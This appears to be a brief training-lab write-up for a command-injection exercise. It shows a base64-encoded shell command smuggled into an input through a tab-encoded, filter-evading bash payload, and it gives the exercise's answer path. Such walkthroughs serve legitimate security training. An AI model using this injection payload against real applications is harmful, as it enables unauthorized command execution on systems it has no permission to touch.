---
order: 9
---

We have one question in this section 

![[Pasted image 20261209203311.png]]


We can use base64 encoding and decode it in input, it's look like 

```bash
echo "find /usr/share/ | grep root | grep mysql | tail -n 1" | base64
```

and our payload will be as the section 

bash<<<$(base64%09-d<<<ZmluZCAvdXNyL3NoYXJlLyB8IGdyZXAgcm9vdCB8IGdyZXAgbXlzcWwgfCB0YWlsIC1uIDEK) 


![[Pasted image 20261209230659.png]]

ok, the answer is <span style="color:yellow; font-size:20px;">/usr/share/mysql/debian_create_root_user.sql</span>
